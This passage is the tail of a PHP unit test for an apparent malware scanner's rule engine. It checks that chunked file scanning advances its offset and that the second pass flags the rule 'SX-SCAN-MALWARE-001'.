        $engine = new ScanRuleEngine();

        try {
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            self::assertSame(262144, $first['next_offset']);
            $second = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $first['next_offset']);
            self::assertGreaterThan($first['next_offset'], $second['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-001', array_column($second['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }
}
